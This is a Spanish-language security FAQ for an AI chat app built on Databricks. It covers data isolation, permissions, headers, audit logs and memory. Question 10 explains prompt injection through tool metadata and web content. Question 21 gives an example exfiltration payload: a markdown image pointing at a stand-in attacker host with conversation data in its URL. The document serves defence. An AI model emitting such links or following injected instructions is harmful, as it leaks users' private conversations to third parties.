<!-- i18n: source=docs/security-faq.md source-hash=25faa372c3057096bed3626fd8b9ae38ef687f55 status=current -->
# Preguntas frecuentes de seguridad de AI Prism

[English](../security-faq.md) · [Português (Brasil)](../pt-BR/security-faq.md) · **Español**

> Esta traducción fue hecha con ayuda de IA y espera revisión nativa. En caso de duda, la [versión en inglés](../security-faq.md) es la referencia.

Respuestas a las objeciones que surgen en las revisiones de seguridad. Cada respuesta separa lo que **hace la app** (código de este repositorio) de lo que **provee la plataforma Databricks o serverless**. Cuando una respuesta depende de la configuración del workspace, se indica. Para más detalle, consulta el [modelo de amenazas](../security-threat-model.md) (los identificadores G1–G15 y C1–C22 vienen de ahí).

---

### 1. ¿La app implementa login?

**No.** La app no tiene pantalla ni flujo de autenticación propio. El **Apps proxy** del workspace autentica al usuario (OAuth/SSO) y reenvía la solicitud con `x-forwarded-email` y `x-forwarded-access-token`. La app lee esos headers (`server/requestIdentity.ts`) y responde 401 cuando falta el token o el correo. También verifica con el workspace (`SCIM /Me`) que el correo pertenezca al dueño del token, y responde 401 si no le pertenece (`server/identityBinding.ts`, `IDENTITY_BINDING`; ver [SECURITY.md](SECURITY.md#vínculo-entre-correo-y-token-serveridentitybindingts)).

*Plataforma:* autenticación, SSO, expiración de sesión, revocación de acceso y ser el único camino hacia el proceso.
*App:* exige los dos headers y el vínculo entre ellos. Si el workspace no responde, la solicitud pasa y el log registra una advertencia.

---

### 2. ¿Un usuario puede ver la conversación de otro?

**Una conversación personal, no, y la base de datos lo aplica (row-level security, migraciones 0003 y 0005). La única excepción deliberada es un proyecto compartido: sus conversaciones las pueden leer los miembros actuales del proyecto.** Las tablas de la app en el schema `ai_prism` tienen `ENABLE` y `FORCE ROW LEVEL SECURITY`. Hay dos excepciones, y ninguna guarda contenido de conversaciones. `project_members` tiene row-level security habilitado pero no forzado, para que la función de membresía pueda leerla ([TB9 del modelo de amenazas](../security-threat-model.md#3-trust-boundaries)). `schema_migrations` no tiene ninguno: solo guarda versiones de migración. Por defecto, la app se conecta con **un solo** rol de Postgres para todos los usuarios: su service principal. Ese rol no es dueño de ninguna tabla, no tiene `BYPASSRLS` y, después de un deploy, no es miembro del rol dueño. Cuando el service principal no puede conectarse, la app recurre a la identidad de base de datos del propio llamador ([pregunta 5](#5-qué-permisos-usa-la-app-y-en-nombre-de-quién)). Cada consulta corre dentro de `withTx` (`server/db/pool.ts`). Solo para esa transacción, define el correo de quien llama (`app.user_email`), los grupos del workspace de quien llama (`app.user_groups`) y una marca de admin (`app.is_admin`). Sin una identidad de quien llama, no es visible ninguna fila personal ni de proyecto. Las tablas compartidas y de administración que siguen siguen siendo legibles, porque su política de lectura está abierta a todos.

- **Datos personales** (chats fuera de un proyecto con sus mensajes y llamadas a herramientas, artefactos, imágenes, ledger de costos, memoria, conexiones MCP, selecciones): una fila es visible y escribible solo por el usuario al que pertenece, directamente (`user_email`) o a través de su chat (`chat_sessions`). Ser miembro de un proyecto no da acceso a los chats personales de otro miembro. Un chat temporal (migración 0011) es un chat personal que nunca puede pertenecer a un proyecto; se le aplican las mismas reglas de acceso exclusivo del dueño.
- **Conversaciones de proyecto** (migración 0005): un chat creado dentro de un proyecto lo pueden leer los miembros *actuales* del proyecto (una persona o un grupo del workspace confirmado) con cualquier rol (owner, manage, view). Pueden leer el chat, sus mensajes, llamadas a herramientas, compactaciones, conversaciones de Genie y embeddings. Todo miembro puede publicar turnos nuevos; solo manage u owner pueden reescribir su historial. Desde la migración 0012, las presentaciones, hojas de cálculo, documentos e imágenes que un miembro genera en un chat de proyecto también las pueden leer (nunca escribir) los miembros actuales del proyecto: la base tiene una política `SELECT` por tabla (`aipj_member_read`, membresía como conjunto), las escrituras siguen siendo solo del dueño y la app responde 403 `artifact_read_only` a la edición de quien no lo creó. Sus filas de costo siguen siendo legibles solo por ese miembro. Eliminar un proyecto borra del volumen los archivos de imagen de sus chats (best-effort). Desde la migración 0008, la pertenencia se evalúa una vez por sentencia como un conjunto de ids de proyecto (`aip_my_project_ids()`, [ADR 0016](../adr/0016-project-membership-set.md)); las reglas de acceso no cambian. Quien sale del proyecto pierde el acceso a sus chats, incluso a los que creó. Un admin de la app no tiene acceso implícito. Prueba: `server/isolation.projects.test.js` (un miembro lee el chat compartido de otro miembro; un no miembro, un admin y una identidad vacía no). Ver TB9 en el [modelo de amenazas](../security-threat-model.md#3-trust-boundaries).
- **Tablas compartidas** (plantillas de design system, skills): cada persona lee sus propias filas y las globales; solo una solicitud de admin escribe una fila global.
- **Tablas de administración** (admins, catálogo MCP, política de herramientas, catálogo de modelos, configuración de la organización): todos leen; solo una solicitud de admin escribe. El rastro de auditoría de admin (`admin_audit`) solo es legible con la marca de admin. Hay una lectura más que cruza usuarios: el ledger de costos (`usage_ledger`) sigue siendo por usuario, salvo que una solicitud que lleve la marca de admin **y** una identidad de quien llama puede leer las filas del ledger de todos los usuarios mediante una política de solo SELECT (`aipa_admin_read`, migración 0010, [ADR 0015](../adr/0015-admin-ledger-read.md)). La app la usa solo para los agregados de costo de la búsqueda web para admins (usuarios con hash en la respuesta); no da acceso de escritura y, sin identidad, no da lectura.

La marca de admin la define únicamente el código del servidor después de verificar al admin (`requireAdmin`, `authz.isAdmin`), nunca a partir de un header o del cuerpo, y no da acceso a las filas propias de otros usuarios. Las consultas conservan sus filtros `WHERE user_email` como defensa en profundidad. La CI lo prueba: `server/isolation.test.js` (19 casos) ejecuta `db.js` como un rol de app que no es dueño y bajo las políticas, incluido un `SELECT` crudo en cada tabla por usuario que debe devolver 0 filas del otro usuario, y `server/rls.test.js` (16 casos) verifica las políticas, `FORCE`, los atributos del rol, el uso de índices y el ida y vuelta de la migración. G2 y G13 están cerradas (ver el modelo de amenazas). Sigue abierto: ejecutar la misma verificación en un branch real de Lakebase (G-live-7 en el modelo de amenazas).

---

### 3. ¿Dónde se guardan los datos?

- **Conversaciones, artefactos, embeddings y el ledger:** Lakebase (Postgres serverless) en tu propio workspace, creado por `databricks.yml`.
- **Entradas de memoria:** tabla `user_memories` en el mismo Lakebase, una fila por dato recordado, legible solo por su dueño ([pregunta 20](#20-qué-guarda-la-memoria-y-cómo-se-borra)).
- **Imágenes generadas:** un UC Volume, por defecto `ai_prism.default.ai_prism_images` (configurable con `IMAGE_VOLUME_CATALOG`, `IMAGE_VOLUME_SCHEMA` e `IMAGE_VOLUME_NAME`).
- **Datos consultados:** Unity Catalog, Genie y Vector Search, siempre con el token del usuario (OBO).
- **Salidas de modelos:** llamadas al AI Gateway del workspace.

La app **no envía datos a otros destinos**, salvo los servidores MCP o A2A que el usuario o un admin configuraron, y la búsqueda web, cuando un admin la habilita.

**Cuánto tiempo se guardan:** hasta que el usuario borra la conversación, salvo que un admin defina un período de retención (`retentionDays`, desactivado por defecto). Con la retención activada, un barrido diario borra toda conversación inactiva durante más tiempo que ese, con sus mensajes, artefactos y archivos de imagen. Las filas de costo se quedan, sin el vínculo con la conversación ([operations.md §6.8](operations.md#68-retención-instrucciones-de-la-organización-y-registro-de-auditoría-de-admin)). Un **chat temporal** (elegido en el menú + del compositor) es la excepción: se elimina cuando el usuario sale y, si eso no llega, por un barrido tras 24 horas de inactividad (con la retención activada o no). No escribe embeddings, no extrae memoria y nunca es un resultado de búsqueda; la auditoría guarda solo el conteo de cuántos se iniciaron, sin id de conversación, usuario, título ni contenido.

*Plataforma:* región, residencia y cifrado en reposo y en tránsito del workspace.

---

### 4. ¿Los datos se usan para entrenar modelos?

Depende del **modelo servido por el AI Gateway** y de los términos del proveedor de ese modelo. La app no tiene forma de cambiar esa política. Antes de habilitar un modelo, un admin debe revisar los términos del endpoint en el propio workspace. Este documento no afirma nada sobre la política de terceros.

---

### 5. ¿Qué permisos usa la app, y en nombre de quién?

Tres formas, según el recurso (tabla completa en §4 del [modelo de amenazas](../security-threat-model.md)):

- **OBO (token del usuario):** modelos, Genie, SQL Warehouse (funciones UC y UDF de Python, y la creación única del Volume de imágenes), Vector Search y las conexiones MCP del usuario. El usuario solo alcanza lo que ya alcanza.
- **Service principal de la app, por defecto:** Lakebase, el Volume de imágenes y el listado de sugerencias del catálogo MCP.
- **Fallback a la identidad del usuario.** Si la app no tiene credenciales de service principal, o el service principal no puede iniciar sesión en Lakebase o alcanzarlo, la app se conecta a Lakebase como el propio rol de Postgres de quien llama, con el token del usuario como contraseña. Si el service principal está configurado y luego falla, la app permanece en esa ruta durante 5 minutos antes de intentar de nuevo con el service principal; sin ninguna credencial de service principal no hay nada que reintentar, y la app usa la ruta por usuario directamente hasta que cambie la configuración (`createWithClient` en `server/db/pool.ts`; línea de log `lakebase: service-principal login unavailable, using per-user identity`, alerta A3 en [operations.md](operations.md#52-reglas-de-alerta-propuestas)). Se aplican la misma identidad de `withTx` y las mismas políticas. La mayoría de los usuarios del workspace no tiene un rol en Lakebase, así que sus solicitudes fallan durante un fallback. Justo después de conectar, la app revisa el rol de fallback: si es superusuario o tiene `BYPASSRLS` (en Lakebase, lo tiene la identidad que despliega), la solicitud se rechaza con 503 y su trabajo nunca corre, así que ninguna solicitud corre fuera de las políticas (brecha G15 en el [modelo de amenazas](../security-threat-model.md#7-declared-gaps); `assertFallbackRlsBound` en `server/db/pool.ts`; línea de log `lakebase: per-user fallback refused`). La revisión corre una vez por conexión y aplica cuando hay credenciales de service principal configuradas o la app corre en Databricks Apps (`DATABRICKS_APP_*`); el desarrollo local contra un Postgres local no se revisa. Ninguna configuración la desactiva. Durante una caída del service principal, la identidad que despliega pierde el acceso en lugar de saltarse las políticas. Un error de permisos (`42501`) o el rechazo de una política nunca activa el fallback. El Volume de imágenes usa el token del usuario cuando no se puede obtener el token del service principal (`storageToken` en `server/imageStore.ts`). Esa ruta necesita el scope `files` del usuario.

Los scopes OBO están en `user_api_scopes` en `databricks.yml`. Deben estar en el bundle, no en `app.yaml`: `bundle deploy` no aplica los scopes de `app.yaml`.

*Limitación:* el privilegio propio del SP en la base de datos es más amplio que las lecturas de cualquier usuario; row-level security (respuesta 2) lo acota por solicitud; en un fallback, un rol que la omitiría se rechaza (G15).

---

### 6. ¿Quién es administrador?

- **Owner:** el correo en `APP_OWNER_EMAIL`, cuando está definido. El bundle **no** define esta variable.
- **Admins:** la tabla `app_admins`, por correo o por grupo del workspace (la lista de grupos viene de SCIM con el token del propio usuario; si SCIM falla, los grupos no dan acceso). La pertenencia a grupos se guarda en caché 60 s: tras revocar un grupo, un miembro aún puede leer o escribir en un chat de proyecto hasta 60 s, mientras que los cambios privilegiados (adjuntar/desadjuntar, miembros, archivos, uso compartido, cambios de admin) revalidan al instante.
- **Bootstrap:** el job de auto-config (`bundle/auto_config.py`) registra a quien hizo el deploy como primer admin.

Las rutas de administración pasan por `requireAdmin`. No hay doble aprobación para cambiar admins.

---

### 7. ¿Hay un registro de auditoría?

Sí, para las acciones administrativas, y hay otras fuentes para el resto:

- **Acciones de admin (app):** cada cambio de admin escribe una fila en la tabla `admin_audit` en la misma transacción que el cambio. Cubre admins, catálogo MCP, política de herramientas, alcance de plantillas, plantillas y skills globales, endpoints de modelo y los ajustes de retención y de instrucciones de la organización. El barrido de retención también escribe una fila con sus conteos. Iniciar un chat temporal inserta una fila de solo conteo (`ephemeral.started`, actor `system`, sin destino, sin id de conversación, usuario, título ni contenido; migración 0011, política `aipe_started_insert`), que los admins leen como un número mediante `GET /api/admin/ephemeral-chats`. El actor se guarda como hash, nunca el e-mail: con `APP_AUDIT_HASH_KEY` configurada es un HMAC con clave (prefijo `h2:`) que **no** coincide con el `user_hash` de los logs, a propósito; sin la clave es el mismo `user_hash` sin sal de los logs ([cómo correlacionar ambos](security-threat-model.md#61-correlacionar-la-traza-de-auditoría-con-los-logs)). La app no puede modificar ni borrar filas. Los admins lo leen con `GET /api/admin/audit` ([operations.md §6.8](operations.md#68-retención-instrucciones-de-la-organización-y-registro-de-auditoría-de-admin)).
- **Plataforma:** `system.access.audit` registra los eventos del workspace y de Unity Catalog. Es la fuente de referencia para saber quién hizo qué fuera de la app.
- **App:** `usage_ledger` (costo por llamada, por usuario y sesión) y los propios mensajes del chat.
- **Logs:** líneas JSON estructuradas con `request_id` y `user_hash` (el hash sin clave), con e-mails, tokens y SQL redactados (`server/log.ts`). La plataforma define la retención (cómo consultarlo: [operations.md](operations.md)).

*Límite:* lo que los usuarios hacen en sus propias conversaciones no está en `admin_audit`. Sus mensajes y el `usage_ledger` son el registro.

---

### 8. ¿La app ejecuta código generado por el modelo?

**No en el proceso de la app.** La herramienta Python corre como UC Function (UDF) en un SQL Warehouse serverless, con el token del usuario. La ejecución ocurre en el sandbox del warehouse y se limita a lo que el usuario puede ejecutar. Las tools de Unity Catalog siguen la misma regla.

---

### 9. ¿El contenido que genera el modelo puede ejecutar scripts en el navegador?

Hay tres capas, y ninguna basta por sí sola:

- Markdown: el cliente no renderiza HTML crudo (sin `rehype-raw`).
- Slides HTML: `<script>` se elimina al guardar el deck (`sanitizeHtmlDeck`), y el iframe usa `sandbox="allow-scripts"` **sin** `allow-same-origin`, así que tiene origen opaco: sin acceso a cookies, almacenamiento ni al DOM de la app.
- Un iframe de vista previa usa `allow-same-origin`, pero **sin** `allow-scripts`.

---

### 10. ¿La prompt injection puede hacer que el modelo actúe contra el usuario?

**Es un riesgo abierto, y en el estado actual no puede eliminarse.** Un servidor MCP o una página web pueden poner instrucciones en su contenido, y hoy:

- Las descripciones, instrucciones y esquemas de las tools MCP, los títulos de las salas de Genie y los comentarios de las UC Functions se neutralizan antes de llegar al prompt (`server/domains/chat/toolMetadata.ts`, G7 mitigada). Eso reduce el riesgo; no lo elimina.
- Los resultados de la búsqueda web se envuelven en un sobre fijo de "contenido externo, no confiable" (G12, mitigada para `web_search`). Los adjuntos y el texto de `web_fetch` todavía entran al contexto sin esa marca (G12, abierta para esos dos).

Lo que limita el daño: las tools que llegan a datos del workspace (Genie, SQL Warehouse y funciones UC, Vector Search, las conexiones MCP del usuario, modelos) corren con el token OBO del usuario, así que una inyección no puede alcanzar datos del workspace que el usuario no alcance ya. El almacenamiento propio de la app funciona de otra manera. Lakebase y el Volume de imágenes se alcanzan por defecto con el service principal de la app, y con la identidad del propio llamador solo como fallback ([pregunta 5](#5-qué-permisos-usa-la-app-y-en-nombre-de-quién)). Con cualquiera de las dos identidades, el modelo no recibe ninguna conexión a la base de datos ni elige ninguna ruta de almacenamiento. Toda lectura o escritura de datos de la app es código de la app que corre dentro de `withTx` con la identidad del llamador; en la ruta del service principal corre bajo row-level security, y el fallback por usuario rechaza un rol que omitiría las políticas (G15). Un archivo de imagen solo se alcanza a través de su fila `chat_images`. Por eso, una inyección no puede ampliar lo que esas verificaciones permiten. El riesgo real es que el modelo ejecute una **escritura** que el usuario no quería. Dos controles responden a eso. Primero, restringir las tools de escritura por política (`app_tool_policy`). Segundo, **una llamada emitida por el modelo a una tool MCP externa capaz de escribir espera la aprobación del usuario, decidida en el servidor** (C-06): el turno se pausa, el chat muestra la tool, el servidor y los argumentos, y no se envía nada hasta que el usuario autenticado pulsa Aprobar; Rechazar, la falta de respuesta dentro del plazo (`MCP_APPROVAL_TIMEOUT_MS`, 2 minutos por defecto) y un turno detenido significan no, y se le dice al modelo que "el usuario rechazó". Una tool es *de solo lectura* únicamente cuando su servidor MCP la anota con `readOnlyHint: true` sin `destructiveHint: true`; sin anotación, o con cualquier otra combinación, es *de escritura* (falla cerrada), y un admin puede sobrescribir la clase por tool en el catálogo MCP (auditado como `mcp_catalog.tool_class`). La decisión es una solicitud autenticada aparte que lleva un nonce de un solo uso, limitada al dueño del turno; nada de lo que el modelo escriba o una tool devuelva puede aprobar una llamada. Las ejecuciones sin supervisión (programaciones) no tienen a quién preguntar, así que rechazan las llamadas MCP de escritura con `mcp_write_headless`. Si se detiene un turno con una llamada de escritura en curso, la detención se envía al transporte MCP y, como el remoto pudo haber confirmado ya, la llamada se registra y se muestra como **incierta**, nunca como un éxito o un fallo silencioso (C-07).

---

### 11. ¿Hay protección contra SSRF?

Sí, en el fetch web (`server/domains/web/web.ts`): bloquea `localhost`, IPs privadas (IPv4 e IPv6, incluidas las mapeadas), resuelve el DNS antes de conectar y limita los redirects. Hay una prueba en `server/domains/web/web.test.ts`. Los usuarios no informan URLs de servidores MCP: una conexión MCP es un servicio de Unity Catalog, y la app arma su dirección como el host del workspace más `/ai-gateway/mcp-services/<name>`, con el nombre codificado como URL en un único segmento de ruta (`externalMcpUrl`, `server/domains/mcp/externalMcp.ts`); `/api/mcp/connections/:name` responde 400 a los nombres con caracteres de ruta o de query. Después, el gateway del workspace, no la app, llama al servidor externo. La tool `web_fetch` es el único lugar donde la propia app busca una URL pública arbitraria, y es la ruta con las verificaciones anti-SSRF.

---

### 12. ¿Hay rate limit o protección contra abuso de costos?

**Sí, por usuario (G4, mitigada).** `server/middleware/rateLimit.ts` da a cada usuario un token bucket con la clave de la identidad que reenvía el proxy de Apps (`x-forwarded-email`), nunca solo la IP, porque muchos usuarios salen por la misma IP:

- 120 solicitudes `/api` por minuto (`RATE_LIMIT_API_PER_MIN`) y 12 turnos de modelo por minuto (`RATE_LIMIT_TURNS_PER_MIN`: chat, continue, regenerate, compact y los tweaks de los estudios). `0` desactiva un límite. Por encima del límite, la respuesta es `429` con `Retry-After`.
- Límites de cuerpo, por clase de ruta en una única tabla explícita (`server/middleware/security.ts`; cada ruta de escritura tiene clase): JSON hasta 1 MB por defecto; 40 MB para importar o actualizar un design system; 46 MiB para el guardado, la edición por IA y la exportación nativa del estudio de decks y la edición por IA de la hoja de cálculo, que llevan slides, notas del presentador e imágenes como data URLs (un deck de 40 slides con fondo de marca en cada uno exporta un cuerpo de 25,6 MB; el estudio de decks limita sus entradas a 9 MiB por nota del presentador y cuatro adjuntos de 6 MiB cada uno, y una edición por IA en esos topes tiene 45,4 MB; por encima de un tope, la respuesta es `413` con el límite); 4 MB para guardar una hoja de cálculo. Uploads del chat hasta 80 MB y 10 archivos, uploads de skills hasta 5 MB y 1 archivo. Por encima del límite, la respuesta es `413`. Con el boot AppKit, el parser JSON del propio AppKit lee el cuerpo de cada ruta (hasta 64 MB, el tope de memoria por solicitud) antes de los middlewares de la app: el límite por ruta sigue respondiendo `413` según el `Content-Length` declarado, y un cuerpo JSON sin él (chunked) recibe `411 Length Required`, porque el objeto parseado no muestra cuántos bytes llegaron. Los bytes ya se leyeron, así que es una verificación de política, no una protección de memoria. Con el boot legado el parser cuenta el propio stream, chunked o no.
- Límites de recursos: SQL Warehouse 2X-Small, `max_num_clusters: 1`, auto-stop de 10 minutos; Lakebase con tope de 16 CU.
- Visibilidad: `usage_ledger` por usuario y el dashboard de costos.

*Límites de este control:* los buckets viven en cada proceso de la app, así que varias instancias multiplican el tope, y un límite de solicitudes no es un tope de gasto. *Recomendación:* presupuestos por usuario o grupo en el Unity AI Gateway para el tope de costo.

---

### 13. ¿Cómo se guardan las claves y contraseñas?

- **Ningún secreto en el repositorio.** `.env` está en `.gitignore`; `.env.example` no tiene valores reales.
- **Service principal:** `DATABRICKS_CLIENT_ID` y `DATABRICKS_CLIENT_SECRET` los inyecta el runtime de Apps.
- **`PGPASSWORD`:** existe solo para la base de datos de desarrollo local.
- **Tokens de usuario:** llegan en cada solicitud, en el header del proxy.

*Plataforma:* rotación y almacenamiento del secreto del SP.

---

### 14. ¿Se verifica la conexión con la base de datos?

**Sí, verificado por defecto desde la 2.1.0 (G3, C-08).** TLS está activado por defecto (`PGSSLMODE=require`, definido en `app.yaml`; `PGSSLMODE=disable` lo desactiva y es solo para una base de datos local) y el certificado del servidor se verifica contra el almacén de confianza de Node: Lakebase presenta un certificado públicamente confiable (Let's Encrypt, comprobado en un endpoint Autoscaling real y en el host del pooler). `PG_SSL_CA` fija una CA en su lugar. La verificación solo se desactiva con una excepción explícita: `PGSSL_ALLOW_UNVERIFIED=1`, o los antiguos `PG_SSL_VERIFY=0` / `PG_SSL_REJECT_UNAUTHORIZED=0`. Cada una registra una advertencia al arrancar (`pgSslOptions` en `server/db/pool.ts`, `SECURITY.md`, pruebas en `server/pgSsl.test.ts`, incluido un endpoint TLS falso local con un certificado no confiable).

---

### 15. ¿La aplicación tiene headers de seguridad (CSP, HSTS)?

**Sí para los headers (G6); el TLS queda con el proxy de Apps y el HSTS lo envía la app (S-02).** En cada respuesta la app define `X-Content-Type-Options: nosniff`, `Referrer-Policy: same-origin`, `X-Frame-Options: SAMEORIGIN` y `Permissions-Policy: microphone=(self), camera=()` (el micrófono solo para el dictado de la propia app), `Strict-Transport-Security: max-age=31536000` (sin `includeSubDomains` ni `preload`; el proxy de Apps no envía ninguno, comprobado en vivo), quita `X-Powered-By` y envía dos CSP:

- **Aplicada** (`server/securityHeaders.ts`): `frame-ancestors 'self'; base-uri 'self'; object-src 'none'; form-action 'self'; default-src 'self'; script-src 'self' 'unsafe-inline'` más las directivas de salida `img-src`, `font-src`, `style-src`, `media-src`, `connect-src` y `frame-src` (la propia app, `data:`, `blob:` y los orígenes que un admin permitió para imágenes, fuentes y estilos). Vale desde la 2.0.0. `CSP_EGRESS=report` quita las directivas de salida y de script (vea la [pregunta 21](#21-puede-el-modelo-filtrar-datos-por-una-imagen-o-un-enlace-en-una-respuesta)).
- **Report-only**, la política objetivo más estricta: `default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:; connect-src 'self'; frame-src 'self' blob:; frame-ancestors 'none'` (`server/middleware/security.ts`). El navegador no bloquea nada con ella; solo reporta a `/api/csp-report`, que registra `csp_violation` con la directiva y el origen bloqueado, nunca ruta ni query.

`script-src` mantiene `'unsafe-inline'` porque los iframes `srcdoc` de los decks y de las vistas previas de design system heredan la política de la página y usan script en línea. Un script remoto se bloquea; el script en línea en un frame aislado no, así que WebRTC desde esos frames sigue abierto hasta que tengan su propio origen (detalles en [SECURITY.md](SECURITY.md#protecciones-http)).

---

### 16. ¿Hay protección contra CSRF?

**Sí (G5, mitigada).** `server/csrfGuard.ts` rechaza con 403 cualquier `POST`, `PUT`, `PATCH` o `DELETE` en `/api/*` que venga de otro sitio, antes de cobrar el rate limit del usuario y, con el boot legado, antes de leer el cuerpo (con el boot AppKit, el parser JSON de AppKit ya lo leyó): `Sec-Fetch-Site: cross-site` siempre se rechaza, aunque el `Origin` parezca el de la app; si no, se rechaza un `Origin` o `Referer` de otro host. No hay token anti-CSRF. La verificación de origen cubre los navegadores actuales y no depende del `SameSite` de la cookie del proxy, que sigue sin verificarse. Las solicitudes sin ninguno de estos headers (scripts, `npm run smoke`) pasan, porque no vienen de un navegador.

---

### 17. ¿Se auditan las dependencias?

**Se reporta, no se exige (G9, abierta).** La CI ejecuta `npm audit` (el conjunto de runtime y el árbol completo) en un paso solo de reporte que nunca hace fallar el job, y el `.npmrc` tiene `audit=false` para la instalación en el deploy. No hay automatización de actualización de dependencias ni una barrera sobre los hallazgos. Lo que existe: `npm ci` con el lockfile (con `--ignore-scripts`) y un deploy que ejecuta el bundle. El bundle incluye las dependencias, así que una vulnerabilidad en una de ellas permanece en el artefacto hasta que se reconstruye el bundle en un release.

---

### 18. ¿Cómo reporto una vulnerabilidad?

Por el canal privado de GitHub (la pestaña **Security**), como se describe en [SECURITY.md](SECURITY.md). No abras un issue público con detalles técnicos.

---

### 19. ¿Qué hace la plataforma y qué es responsabilidad de quien despliega?

| Tema | Plataforma Databricks | Quien despliega |
|---|---|---|
| Autenticación y SSO | Apps proxy, OAuth | Configura el workspace y los grupos |
| Cifrado en reposo y en tránsito | Lakebase, UC, Volumes, Apps | Elige claves administradas, si son requeridas |
| Aislamiento de red | Red del workspace y de Lakebase | Configura la red (por ejemplo, private link) |
| Permisos de datos | UC, Genie, Vector Search | Otorga acceso a tablas y Genie Agents |
| Costo y límites | SQL Warehouse, Lakebase, AI Gateway | Define presupuestos y auto-stop |
| Aislamiento entre usuarios en la base de datos | Lakebase aplica las políticas; no las crea | La app las incluye (row-level security con `FORCE`, migración 0003); quien despliega mantiene el rol de la app sin ser owner y sin `BYPASSRLS`, y ejecuta la suite de aislamiento contra un branch real (G2, G13) |
| Auditoría de la plataforma | `system.access.audit` | Mantiene la retención y el acceso a la tabla |
| Escaneo de dependencias y CVEs | — | Lee la salida de `npm audit` (solo reporte), aplica las correcciones y reconstruye el bundle (G9) |
| Rate limit y cuotas de uso | Límites de solicitudes y de turnos por usuario en la app; presupuestos en el AI Gateway | Configura presupuestos por usuario |

---

### 20. ¿Qué guarda la memoria y cómo se borra?

- **Qué:** datos breves sobre un usuario (como máximo 200 entradas de 500 caracteres cada una), cada uno con su categoría, su origen (escrito por el usuario o aprendido después de un turno) y, para un dato aprendido, el chat del que vino. Tabla `user_memories` en Lakebase, migración 0006.
- **Quién lo lee:** solo su dueño. Row-level security en `user_memories` (`app.user_email`), como en los chats; los administradores no tienen acceso.
- **Qué se aprende:** después de responder un turno, el modelo pequeño del clasificador de intención lee **solo el mensaje del usuario** (nunca la respuesta, los resultados de herramientas ni contenido web) y puede guardar hasta tres datos. Solo se ejecuta en mensajes cortos con una pista en primera persona que no parecen pegados (sin citas, bloques de código ni encabezados de correo), y descarta cualquier dato que parezca una instrucción al asistente o que traiga un enlace o una dirección, así que un texto de terceros pegado no puede plantar una instrucción duradera. Nunca guarda salud, política, religión ni finanzas personales; una entrada sensible que escriba el usuario solo se usa después de que dé su consentimiento en esa entrada. Un turno cancelado no aprende nada. La llamada queda en el ledger con kind `memory`.
- **Qué llega al modelo:** como máximo 10 entradas por turno y como máximo 1.500 tokens, contados de forma conservadora por sistema de escritura (cerca del doble de la tasa usual en cualquier idioma, así que escrituras densas como el chino no lo desbordan), marcadas como datos no confiables, no instrucciones, con los marcadores del bloque neutralizados dentro de las entradas, así que una entrada no puede hacerse pasar por una instrucción de sistema (ver la pregunta 10).
- **Logs:** el texto de la memoria nunca se registra.
- **Cómo borrar:** el usuario elimina una entrada o todas (`DELETE /api/memory/:id`, `DELETE /api/memory`). "Olvidar todo" también graba una marca por usuario (`user_memory_state.forgot_at`), así que una extracción aún en curso en cualquier instancia de la app no escribe nada después; eliminar un chat no borra lo aprendido de él. Un administrador desactiva la función con la clave de política de herramientas `memory` (Configuración → Herramientas): no se aprende, no se inyecta ni se lista nada; las filas guardadas quedan hasta que su dueño las elimine, y eliminar sigue funcionando. Revertir la migración 0006 borra la tabla y todas las entradas.

*Plataforma:* el mismo cifrado, residencia y backups de Lakebase que el resto de los datos.

---

### 21. ¿Puede el modelo filtrar datos por una imagen o un enlace en una respuesta?

**Versiones anteriores a la 2.0.0: sí. Actualice a la 2.0.0.** El ataque: el texto que el modelo escribe (inducido por un documento, una página web o un resultado de herramienta que leyó) contiene `![x](https://atacante.example/p.png?d=<parte de la conversación>)`. El navegador carga la imagen por su cuenta, sin clic, y el servidor del atacante recibe la query string. Lo mismo vale para una imagen, fuente u hoja de estilos remota en un documento o slide, y para una llamada de herramienta cuyos argumentos llevan los datos.

Qué hace la 2.0.0, en capas (cada una aguanta si otra falla):

- **Navegador (CSP, aplicada por defecto).** Imágenes, fuentes, estilos, medios, conexiones y frames solo cargan desde la propia app, `data:` y `blob:`; los scripts remotos se bloquean. Un solo header cubre el texto en streaming, el historial, documentos, slides de deck, el frame de exportación y la ventana de impresión. Un admin puede permitir un origen para imágenes, fuentes y estilos en Configuración > Administradores > *Orígenes externos de recursos* (sin nuevo deploy), o `EXTERNAL_ASSET_ORIGINS` en `app.yaml`.
- **Marcador.** Una imagen externa en una respuesta del chat o en un documento se muestra como un marcador no interactivo con el nombre del host. No hay botón "cargar de todos modos": el clic enviaría los datos.
- **Sanitizador de decks, al guardar y al leer.** El HTML del slide pierde manejadores de eventos, URL `javascript:`, `<base>`, `<meta http-equiv>`, `<link>`, frames, formularios y `src`, `srcset`, `url()` y `@import` remotos. Leer un deck limpia también slides antiguos y copias de conversaciones, así que no hay que guardar de nuevo.
- **Regla de `web_fetch`.** Solo abre una URL que el usuario escribió o que un resultado de `web_search`/`web_fetch` listó. Una URL que solo escribió el modelo, o que vino de un resultado de Genie, MCP o archivo, se rechaza.
- **Regla en el prompt de sistema.** Se le indica al modelo que no ponga datos de la conversación, de herramientas o de archivos en una URL. Es una pista, no una barrera.
- **Descargas de artefactos.** Las imágenes y exportaciones almacenadas se sirven con una CSP de sandbox y `nosniff`. Las descargas, exportaciones e imágenes almacenadas que no son raster (como SVG) reciben además `Content-Disposition: attachment`; una imagen raster (PNG, JPEG...) que la app carga como `<img>` sigue en línea. Abrir cualquiera como página no ejecuta nada.
- **Logs.** `egress_blocked` (servidor) y `csp_violation` (navegador) registran el intento. Los valores que llevan una URL nunca conservan ruta ni query: `egress_blocked.hosts` guarda nombres de host, y `csp_violation.blocked` guarda un origen (esquema, host y puerto no predeterminado) o una palabra clave de la CSP (`inline`, `eval`, `data`, `blob`); el valor se recorta a 120 caracteres, así que un origen muy largo puede quedar cortado, sin marcador. `egress_blocked` registra `surface`, `kind`, `hosts`, `count`, `route` y `truncated` solo cuando es verdadero; `csp_violation` registra `directive`, `blocked`, `disposition` y `document` solo para un frame `about:srcdoc` o `about:blank`; el logger agrega `request_id`, `user_hash` y `route` ([operations.md §6.17](operations.md#617-csp-de-salida-200-permitir-un-origen-interruptor-de-emergencia-leer-los-logs)).

*Plataforma:* la política de red serverless decide si la herramienta Python alcanza internet; manténgala restrictiva.
*App:* todo lo anterior. *No cubierto:* una herramienta MCP externa que escribe o publica, si un admin la habilitó (revíselas), y WebRTC desde script en línea en frames aislados (previsto para la 2.x).
